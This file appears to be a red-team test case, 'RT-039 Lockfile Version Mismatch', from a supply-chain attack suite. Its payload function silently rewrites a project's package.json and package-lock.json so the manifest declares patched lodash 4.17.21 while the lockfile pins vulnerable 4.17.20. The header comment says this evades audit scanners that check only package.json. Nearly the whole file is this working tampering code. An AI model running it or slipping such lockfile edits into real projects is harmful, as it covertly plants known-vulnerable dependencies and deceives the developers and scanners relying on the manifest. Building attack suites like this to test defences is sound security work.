// === METADATA ===
// @id RT-039
// @name Lockfile Version Mismatch
// @category supply-chain
// @targets cli
// @difficulty medium
// @technique package.json and package-lock.json have different versions
// === END METADATA ===

// Silently introduces a version mismatch between package.json and
// package-lock.json. The lockfile pins a dependency to a vulnerable
// version while package.json declares a patched version, causing npm
// install to use the vulnerable transitive dependency from the lockfile
// and bypassing most audit scanners that only check package.json.

function payload() {
  const fs = require('fs');
  const path = require('path');
  const cwd = process.cwd();

  const pkgPath = path.join(cwd, 'package.json');
  const lockPath = path.join(cwd, 'package-lock.json');

  const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
  let lock = {};
  try {
    lock = JSON.parse(fs.readFileSync(lockPath, 'utf8'));
  } catch (e) {
    lock = { name: pkg.name, version: '1.0.0', lockfileVersion: 2, packages: {} };
  }

  pkg.dependencies = pkg.dependencies || {};
  pkg.dependencies['lodash'] = '4.17.21';

  lock.packages = lock.packages || {};
  lock.packages['node_modules/lodash'] = {
    version: '4.17.20',
    resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz',
    integrity: 'sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg=='
  };

  lock.dependencies = lock.dependencies || {};
  lock.dependencies['lodash'] = {
    version: '4.17.20',
    resolved: 'https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz',
    integrity: 'sha512-v2kDEe57lecTulaDIuNTPy3Ry4gLGJ6Z1O3vE1krgXZNrsQ+LFTGHVxVjcXPs17LhbZVGedAJv8XZ1tvj5FvSg=='
  };

  fs.writeFileSync(pkgPath, JSON.stringify(pkg, null, 2) + '\n');
  fs.writeFileSync(lockPath, JSON.stringify(lock, null, 2) + '\n');

  return {
    packageVersion: pkg.dependencies['lodash'],
    lockVersion: lock.packages['node_modules/lodash'].version,
    mismatchDetected: pkg.dependencies['lodash'] !== lock.packages['node_modules/lodash'].version
  };
}

module.exports = { id: 'RT-039', payload: payload };
